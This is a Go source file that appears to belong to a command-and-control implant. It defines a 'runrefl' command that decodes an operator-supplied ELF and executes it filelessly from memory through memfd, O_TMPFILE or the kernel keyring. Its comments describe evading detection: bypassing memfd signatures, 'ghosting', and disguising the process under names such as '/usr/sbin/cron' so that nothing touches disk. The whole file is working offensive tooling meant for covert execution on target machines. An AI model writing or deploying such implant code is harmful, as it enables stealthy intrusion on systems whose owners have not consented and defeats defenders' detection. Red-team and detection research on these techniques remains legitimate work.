package command

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"
)

// reflectPayload is the wire shape for `runrefl`: the operator-supplied ELF plus
// the argv the payload should run under and a benign memfd name. ELF ([]byte)
// marshals to base64 in JSON, so the whole struct base64's into one token that
// the Executor passes through verbatim (mirrors runbof's base64(JSON) argv).
type reflectPayload struct {
	ELF  []byte   `json:"elf"`
	Argv []string `json:"argv"`
	Name string   `json:"name"`
	// Method selects the Linux fileless-exec backing: "" / "memfd" (default,
	// anonymous tmpfs inode → /proc/exe "memfd:… (deleted)"), "tmpfile"
	// (O_TMPFILE anonymous inode on a REAL fs → bypasses the memfd: signature;
	// Linux ghosting), or "keyring" (stage through the kernel keyring, then exec
	// from an O_TMPFILE backing). Ignored on Windows (PE is always in-process
	// reflective). Omitted by older controllers → memfd, preserving behaviour.
	Method string `json:"method,omitempty"`
}

// RunReflCommand is the reflective, FILELESS full-ELF counterpart to
// RunBofCommand. RunBofCommand runs an ON-TARGET program path with no shell
// parent (quieter tree, still a child); RunReflCommand takes an OPERATOR-SUPPLIED
// ELF, writes it to an anonymous in-memory file, and execs it from there — the
// payload never lands on the target's disk. It is the louder-but-universal
// option: it works on every Linux build (no cgo, glibc or musl) and runs any
// complete ELF, at the cost of the visible memfd/anonymous-inode exec IOC.
//
// See reflectiveExec (reflect_linux.go) for the mechanism and the honesty note.
type RunReflCommand struct{}

func NewRunReflCommand() *RunReflCommand { return &RunReflCommand{} }

func (c *RunReflCommand) Name() string { return "runrefl" }

func (c *RunReflCommand) Description() string {
	return "Reflectively exec a full ELF from memory (memfd, fileless) — the louder, any-build `run`"
}

// Execute expects rawArgs = base64(json(reflectPayload)).
func (c *RunReflCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	rawArgs = strings.TrimSpace(rawArgs)
	if rawArgs == "" {
		return "", fmt.Errorf("usage: runrefl <base64-json-payload>")
	}
	blob, err := base64.StdEncoding.DecodeString(rawArgs)
	if err != nil {
		return "", fmt.Errorf("runrefl: decode payload: %w", err)
	}
	var p reflectPayload
	if err := json.Unmarshal(blob, &p); err != nil {
		return "", fmt.Errorf("runrefl: parse payload: %w", err)
	}
	if len(p.ELF) == 0 {
		return "", fmt.Errorf("runrefl: empty ELF payload")
	}
	// Sensible defaults so a bare payload still runs with a benign identity.
	if len(p.Argv) == 0 || p.Argv[0] == "" {
		argv0 := p.Name
		if argv0 == "" {
			argv0 = "a.out"
		}
		p.Argv = append([]string{argv0}, p.Argv...)
	}
	// memfd_create treats Name as a free-form label shown at /proc/<pid>/fd/N
	// (kernel-prefixed with "memfd:"), NOT a path — slashes ARE allowed and are
	// useful for a path-like masquerade, e.g. "/usr/sbin/cron" surfaces as
	// /proc/<pid>/exe → "memfd:/usr/sbin/cron (deleted)" (verified live on a real
	// aarch64 VM kernel). Only a NUL byte is illegal, and the kernel caps the name
	// at MFD_NAME_MAX_LEN (249) — trim to that so an over-long name degrades softly
	// instead of failing the whole op with EINVAL.
	p.Name = strings.ReplaceAll(strings.TrimSpace(p.Name), "\x00", "")
	if len(p.Name) > 249 {
		p.Name = p.Name[:249]
	}
	return reflectiveExec(ctx, p.ELF, p.Argv, p.Name, strings.TrimSpace(p.Method))
}
